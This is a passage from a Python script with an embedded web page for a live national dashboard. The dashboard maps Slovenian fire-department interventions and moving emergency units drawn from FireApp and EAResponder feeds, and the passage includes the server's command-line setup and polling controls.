  ostalo:   {lbl:'OSTALO',    col:'#64748b', svg:'<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2"><path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/><line x1="12" y1="9" x2="12" y2="13"/><line x1="12" y1="17" x2="12.01" y2="17"/></svg>'}
};
function classifyCategory(t){
  const s = (t||'').toLowerCase();
  if(/požar|pozar|gori|dim|ogenj|peč|dimnik|eksplod/.test(s)) return CATS.pozar;
  if(/prometn|nesreč|trč|vozil|avto|avtocest|\bpn\b/.test(s)) return CATS.prometna;
  if(/aed|infarkt|neodziv|utrip|nmp|reševalc|posredovalc|slabost|padec/.test(s)) return CATS.aed;
  if(/reševanj|odpiranj|vrat|dvigal/.test(s)) return CATS.resevanje;
  if(/tehnič|voda|pušč|plin|elektro|strop|črpanj/.test(s)) return CATS.tehnicna;
  if(/poplav|veter|drev|plaz|toč/.test(s)) return CATS.naravna;
  if(/gorsk|grs|planin/.test(s)) return CATS.gorska;
  return CATS.ostalo;
}

function renderCombo(){
  const raw = [];
  for(const it of IVD){
    const hist = isHistoryIv(it);
    raw.push({
      id: 'fa_' + it.id, source: 'FireApp', dept: it.dept || '', time: it.time || '', te: it.te,
      text: it.text || '', naslov: it.naslov || '', lat: it.lat, lon: it.lon,
      closed: hist, status: hist ? 'Zgodovina' : 'V ŽIVO'
    });
  }
  for(const it of EAD){
    raw.push({
      id: it.id, source: 'EAResponder', dept: it.dept || '', time: it.time || '', te: it.te,
      text: it.text || '', naslov: it.naslov || '', lat: it.lat, lon: it.lon,
      closed: !!it.closed, status: it.status || (it.closed ? 'Zaključeno (ReCO)' : 'Aktivna')
    });
  }
  const byEv = new Map(), all = [];
  for(const it of raw){
    const nt = (it.text||'').toLowerCase().replace(/[^a-z0-9čšžćđ]/g,'').slice(0,24);
    const ek = nt ? (nt + '|' + Math.floor((it.te||0)/1800)) : it.id;
    if(byEv.has(ek)){
      const p = byEv.get(ek);
      const ds = (p.dept||'').split(',').map(x=>x.trim()).filter(Boolean);
      for(const d of (it.dept||'').split(',').map(x=>x.trim()).filter(Boolean)){
        if(!ds.includes(d)) ds.push(d);
      }
      p.dept = ds.join(', ');
      if(!p.source.includes(it.source)) p.source = p.source + ' + ' + it.source;
      if(p.lat==null && it.lat!=null){ p.lat=it.lat; p.lon=it.lon; }
      if(!p.naslov && it.naslov) p.naslov = it.naslov;
    }else{
      const c = Object.assign({}, it);
      byEv.set(ek, c);
      all.push(c);
    }
  }
  all.sort((a,b) => (b.te||0) - (a.te||0));

  comboIvLayer.clearLayers();
  comboUnitLayer.clearLayers();
  const nowMs = Date.now();
  for(const d of (ST && ST.departments) || []){
    for(const m of d.mk || []){
      const a = ageFromTe(m.te);
      if(a == null || a > 120) continue; // Strogo izgine po 2 minutah (120s), če ni sveže
      const uKey = (d.did||d.name)+':'+(m.id||m.title);
      const cached = unitPosCache.get(uKey);
      let spd = (m.speed != null && m.speed !== '') ? Number(m.speed) : (cached ? cached.speed : null);
      if(spd != null && !isNaN(spd) && spd > 0){
        comboMovingHold.set(uKey, {m, d, spd, lastSeenMs: nowMs});
      }
    }
  }
  for(const [uKey, item] of comboMovingHold.entries()){
    const {m, d, spd} = item;
    const a = ageFromTe(m.te);
    if(a == null || a > 120 || nowMs - item.lastSeenMs > 120000){
      comboMovingHold.delete(uKey);
      continue;
    }
    const cls = ageCls(a);
    const lbl = '<div class="veh-lbl '+cls+'"><span class="sp" style="color:#4ade80;font-weight:800">'+esc(spd)+' km/h</span>'+(a!=null?' · '+ago(a):'')+'</div>';
    const icon = L.divIcon({
      className:'',
      html:'<div class="veh-wrap"><div class="veh-pin '+cls+'"><span class="v-dot"></span></div>'+lbl+'</div>',
      iconSize:[18,18], iconAnchor:[9,9]
    });
    const ttHtml = '<div class="tt-card"><div class="tt-h">'+esc(m.title)+'</div><div class="tt-sub">'+esc(d.name)+'</div>'+
      '<div class="tt-row"><span class="tag '+cls+'">pred '+ago(a)+'</span><span><b>'+esc(spd)+'</b> km/h</span>'+(m.tt?'<span class="tt-sub">'+esc(m.tt)+'</span>':'')+'</div></div>';
    L.marker([m.lat, m.lon], {icon})
      .bindTooltip(ttHtml, {direction:'top', offset:[0,-14], opacity:1})
      .addTo(comboUnitLayer);
  }
  const todayStr = new Date().toLocaleDateString('sv-SE');
  const isToday = it => {
    if(it.te){
      const d = new Date(it.te * 1000).toLocaleDateString('sv-SE');
      if(d === todayStr) return true;
    }
    return (it.time||'').slice(0,10) === todayStr;
  };
  for(const it of all){
    if(it.lat == null || it.lon == null) continue;
    const a = ageFromTe(it.te);
    if(cFilter === 'today'){
      if(!isToday(it)) continue;
    }else{
      if(a != null && a > 10800) continue;
    }
    const cat = classifyCategory(it.text);
    const isPulse = (a == null || a <= 1800);
    const icon = L.divIcon({
      className:'',
      html:'<div class="cat-pin'+(isPulse?' pulse':'')+'"><span class="c-halo" style="background:'+cat.col+'"></span><span class="c-core" style="background:'+cat.col+'">'+cat.svg+'</span></div>',
      iconSize:[36,36], iconAnchor:[18,18]
    });
    const srcB = '<span class="src-b '+(it.source.includes('FireApp')?'src-fa':'src-ea')+'">'+esc(it.source)+'</span>';
    const ttHtml = '<div class="tt-card"><div class="tt-h" style="color:'+cat.col+'">'+esc(ivShort(it, 65))+'</div>'+
      '<div class="tt-row">'+srcB+'<span class="tag '+(it.closed?'s':'real')+'">'+esc(it.status)+'</span></div>'+
      '<div class="tt-sub" style="margin-top:3px">'+esc(it.dept)+(it.time?' · '+esc(it.time):'')+(a!=null?' · pred '+ago(a):'')+'</div>'+
      (it.naslov?'<div class="tt-sub" style="margin-top:2px;color:#eab308">📍 '+esc(it.naslov)+'</div>':'')+'</div>';
    L.marker([it.lat, it.lon], {icon})
      .bindTooltip(ttHtml, {direction:'top', offset:[0,-18], opacity:1})
      .bindPopup('<div class="pop"><div class="pt">'+esc(ivShort(it, 65))+'</div><div style="margin:4px 0">'+srcB+'</div><div class="pm">'+esc(it.dept)+(it.time?' · '+esc(it.time):'')+'</div><div style="margin-top:5px">'+esc(it.text)+'</div>'+(it.naslov?'<div class="pm" style="color:#eab308">📍 '+esc(it.naslov)+'</div>':'')+'</div>')
      .addTo(comboIvLayer);
  }

  const q = ($('cq').value||'').trim().toLowerCase();
  const activeCnt = all.filter(x => !x.closed).length;
  $('cLiveBadge').textContent = '● ' + activeCnt + ' aktivnih';
  let rows = all;
  if(cFilter === 'FireApp' || cFilter === 'EAResponder') rows = rows.filter(x => x.source.includes(cFilter));
  else if(cFilter === 'active') rows = rows.filter(x => !x.closed);
  else if(cFilter === 'today') rows = rows.filter(isToday);
  if(q) rows = rows.filter(x => (x.text+' '+x.dept+' '+x.naslov+' '+x.source).toLowerCase().includes(q));
  $('cCnt').textContent = rows.length + ' intervencij';
  $('cBody').innerHTML = rows.map(it => {
    const a = ageFromTe(it.te);
    const cat = classifyCategory(it.text);
    const tShort = (it.time||'').slice(11,19) || it.time || '';
    const srcB = '<span class="src-b '+(it.source.includes('FireApp')?'src-fa':'src-ea')+'">'+esc(it.source)+'</span>';
    const liveB = '<span class="c-live'+(it.closed?' closed':'')+'">'+(it.closed?esc(it.status):'NOVO V ŽIVO')+'</span>';
    const depts = (it.dept||'').split(',').map(x=>x.trim()).filter(Boolean);
    const dChips = depts.map(d=>'<span class="c-dchip">'+esc(d)+'</span>').join('');
    return '<div class="c-item'+(it.closed?' closed':'')+'" data-cid="'+esc(it.id)+'">'+
      '<div class="c-top">'+
        '<div class="c-top-l"><span class="c-zaz">Zaznano: '+esc(tShort)+(a!=null?' ('+ago(a)+')':'')+'</span>'+liveB+srcB+'</div>'+
        '<div class="c-cat-r" style="color:'+cat.col+'">'+cat.svg+'<span>'+cat.lbl+'</span></div>'+
      '</div>'+
      '<div class="c-desc">'+esc(it.text)+'</div>'+
      (it.naslov?'<div class="c-addr">📍 '+esc(it.naslov)+'</div>':'')+
      (dChips?'<div class="c-dept-lbl">DRUŠTVO</div><div class="c-depts">'+dChips+'</div>':'')+
    '</div>';
  }).join('') || '<div style="text-align:center;color:var(--muted);padding:24px">Ni intervencij za izbrani filter.</div>';

  $('cBody').querySelectorAll('.c-item[data-cid]').forEach(el => {
    el.onclick = () => {
      $('cBody').querySelectorAll('.c-item').forEach(x => x.classList.remove('sel'));
      el.classList.add('sel');
      const it = all.find(x => x.id === el.dataset.cid);
      if(it && it.lat != null && it.lon != null) comboMap.setView([it.lat, it.lon], 15);
    };
  });
}

function renderAll(){ renderStats(); renderMap(); renderList(); renderCombo(); }

async function poll(){
  try{
    const d = await fetch('/api/state', {cache:'no-store'}).then(r => r.json());
    ST = d; IVD = d.interventions||[]; EAD = d.ea_interventions||[];
    if(seenIvIds === null){
      seenIvIds = new Set(IVD.map(x => String(x.id)));
    }else{
      for(const it of IVD){
        const k = String(it.id);
        if(!seenIvIds.has(k)){
          seenIvIds.add(k);
          showToast(it);
          playAlertChime();
          break;
        }
      }
    }
    $('connPill').classList.remove('err');
    const ps = d.proxy_status;
    $('connTxt').textContent = (ps && ps.mode === 'proxy') ? 'Povezano (Proxy)' : 'Povezano';
    renderAll();
  }catch(e){
    $('connPill').classList.add('err'); $('connTxt').textContent = 'Brez povezave';
    $('ptxt').textContent = 'strežnik nedosegljiv';
  }
}

function switchTab(t){
  TAB = t;
  histLayer.clearLayers();
  if(t === 'i' && uFilter === 'history'){
    uFilter = 'all';
    document.querySelectorAll('#uFilters .pill').forEach(x => x.classList.toggle('on', x.dataset.uf === 'all'));
  }
  $('tab_u').classList.toggle('on', t==='u');
  $('tab_i').classList.toggle('on', t==='i');
  $('tab_h').classList.toggle('on', t==='h');
  $('uFilters').style.display = t==='u' ? 'flex' : 'none';
  $('iFilters').style.display = (t==='i' || t==='h') ? 'flex' : 'none';
  $('sortSel').style.display = t==='u' ? 'block' : 'none';
  renderAll();
}

/* Event Bindings */
function setAppTab(mode){
  $('navCombo').classList.toggle('on', mode==='combo');
  $('navFire').classList.toggle('on', mode==='fire');
  $('navEa').classList.toggle('on', mode==='ea');
  $('comboView').style.display = mode==='combo' ? 'block' : 'none';
  $('eaView').style.display = mode==='ea' ? 'block' : 'none';
  if(mode==='ea'){
    const f = $('eaFrame');
    if(!f.getAttribute('src')) f.setAttribute('src', '/earesponder');
  }
  if(mode==='combo') setTimeout(()=>comboMap.invalidateSize(), 60);
  if(mode==='fire') setTimeout(()=>map.invalidateSize(), 60);
}
$('navCombo').onclick = () => setAppTab('combo');
$('navFire').onclick = () => setAppTab('fire');
$('navEa').onclick = () => setAppTab('ea');
$('btnComboFit').onclick = () => comboMap.setView([46.12, 14.9], 8);
$('cq').oninput = () => renderCombo();
document.querySelectorAll('#comboPanel .pill').forEach(p => {
  p.onclick = () => {
    document.querySelectorAll('#comboPanel .pill').forEach(x => x.classList.remove('on'));
    p.classList.add('on'); cFilter = p.dataset.cf; renderCombo();
  };
});
$('tab_u').onclick = () => switchTab('u');
$('tab_i').onclick = () => switchTab('i');
$('tab_h').onclick = () => switchTab('h');
$('ivAgeSel').onchange = e => { ivMapMaxAge = parseInt(e.target.value, 10); if(isNaN(ivMapMaxAge)) ivMapMaxAge = 21600; renderAll(); };
$('q').oninput = () => renderList();
$('qClear').onclick = () => { $('q').value=''; renderList(); $('q').focus(); };
$('sortSel').onchange = e => { sortBy = e.target.value; renderList(); };
$('btnSide').onclick = () => document.body.classList.toggle('side-collapsed');
$('btnFit').onclick = () => { fitSlovenia(); };
$('btnActive').onclick = () => { fitActiveUnits(); };
$('btnSound').onclick = () => {
  soundOn = !soundOn;
  $('btnSound').classList.toggle('on', soundOn);
  $('btnSound').textContent = soundOn ? '🔔 Zvok VKL' : '🔔 Zvok';
};
$('btnFs').onclick = () => {
  if(!document.fullscreenElement) document.documentElement.requestFullscreen().catch(()=>{});
  else document.exitFullscreen().catch(()=>{});
};

$('chip_units').onclick = () => {
  switchTab('u'); uFilter='active';
  document.querySelectorAll('#uFilters .pill').forEach(x => x.classList.toggle('on', x.dataset.uf==='active'));
  renderAll(); fitActiveUnits();
};
$('chip_iv').onclick = () => { switchTab('i'); };
$('chip_trk').onclick = () => {
  switchTab('u'); uFilter='tracks';
  document.querySelectorAll('#uFilters .pill').forEach(x => x.classList.toggle('on', x.dataset.uf==='tracks'));
  renderList();
};

document.addEventListener('keydown', e => {
  if(e.key === '/' && document.activeElement !== $('q')){ e.preventDefault(); $('q').focus(); }
  else if(e.key === 'Escape'){
    if(document.activeElement === $('q')){ $('q').value=''; renderList(); $('q').blur(); }
    else $('detail').classList.remove('open');
  }
});

document.querySelectorAll('#uFilters .pill').forEach(p => {
  p.onclick = () => {
    document.querySelectorAll('#uFilters .pill').forEach(x => x.classList.remove('on'));
    p.classList.add('on'); uFilter = p.dataset.uf; renderAll();
  };
});
document.querySelectorAll('#iFilters .pill').forEach(p => {
  p.onclick = () => {
    document.querySelectorAll('#iFilters .pill').forEach(x => x.classList.remove('on'));
    p.classList.add('on'); iFilter = p.dataset.if; renderList();
  };
});
document.querySelectorAll('.l-pill').forEach(p => {
  p.onclick = () => {
    const k = p.dataset.layer;
    layersOn[k] = !layersOn[k];
    p.classList.toggle('on', layersOn[k]);
    renderMap();
  };
});
document.querySelectorAll('.bm-btn').forEach(b => {
  b.onclick = () => {
    const k = b.dataset.bm;
    if(!BASEMAPS[k]) return;
    document.querySelectorAll('.bm-btn').forEach(x => x.classList.remove('on'));
    b.classList.add('on');
    map.removeLayer(activeBM);
    activeBM = BASEMAPS[k].addTo(map);
  };
});

setInterval(() => { $('clock').textContent = new Date().toLocaleTimeString('sl-SI', {hour12:false}); }, 1000);
poll(); setInterval(poll, 15000);
</script></body></html>"""

def main():
    ap = argparse.ArgumentParser(description="National live dashboard for FireApp feeds")
    ap.add_argument("--list", default="", help="department CSV (drustvoID,name,monA); auto-finds depts_all.csv")
    ap.add_argument("--depts", default="", help="comma-separated drustvoID filter")
    ap.add_argument("--limit", type=int, default=0, help="only first N departments (lighter)")
    ap.add_argument("--poll-workers", type=int, default=8, help="background poll concurrency (default 8)")
    ap.add_argument("--rate", type=int, default=12, help="max upstream requests/second (default 12)")
    ap.add_argument("--cycle", type=int, default=45, help="min seconds between refreshes of a department")
    ap.add_argument("--ui-interval", type=int, default=4, help="dashboard refresh seconds")
    import os
    ap.add_argument("--port", type=int, default=int(os.environ.get("PORT", "8080")))
    ap.add_argument("--host", default=os.environ.get("HOST", "0.0.0.0" if os.environ.get("PORT") else "127.0.0.1"))
    ap.add_argument("--no-interventions", action="store_true")
    ap.add_argument("--show-drills", action="store_true", help="include VAJA/TEST interventions")
    args = ap.parse_args()

    import os
    path = args.list
    if not path:
        for c in ["depts_all.csv", "recon/depts_all.csv", os.path.join(os.path.dirname(__file__), "depts_all.csv")]:
            if os.path.exists(c): path = c; break
    depts = []
    if path and os.path.exists(path):
        with open(path, newline="", encoding="utf-8-sig") as f:
            for r in csv.DictReader(f):
                monA = (r.get("monA") or "").strip()
                if monA:
                    depts.append({"did": (r.get("drustvoID") or "").strip(),
                                  "name": (r.get("name") or "").strip(), "monA": monA})
    if not depts:
        print("ERROR: department list not found (depts_all.csv)."); return
    if args.depts:
        want = set(x.strip() for x in args.depts.split(",") if x.strip())
        depts = [d for d in depts if d["did"] in want]
    if args.limit:
        depts = depts[:args.limit]

    load_extra_data(os.path.dirname(os.path.abspath(__file__)))

    global POLLER
    POLLER = Poller(depts, workers=max(1, args.poll_workers), cycle=max(5, args.cycle), rate=max(1, args.rate))
    POLLER.start()
    IV_CFG["enabled"] = not args.no_interventions
    IV_CFG["real_only"] = not args.show_drills
    threading.Thread(target=iv_loop, daemon=True).start()
    threading.Thread(target=ea_loop, daemon=True).start()

    print("=" * 64)
    print("National Live Dashboard:  http://%s:%d" % (args.host, args.port))
    print("Departments: %d | poll workers: %d | rate cap: %d req/s | per-dept cycle: %ds" %
          (len(depts), args.poll_workers, args.rate, args.cycle))
    print("Interventions: %s | list: %s" % ("OFF" if args.no_interventions else ("REAL only" if not args.show_drills else "ALL"), path))
    print("Estimated first full sweep: ~%ds (then continuous refresh)" % int(len(depts) / max(1, args.rate)))
    print("Press Ctrl+C to stop.")
    print("=" * 64)
    srv = ThreadingHTTPServer((args.host, args.port), Handler)
    try: srv.serve_forever()
    except KeyboardInterrupt: print("\nstopped")

if __name__ == "__main__":
    main()
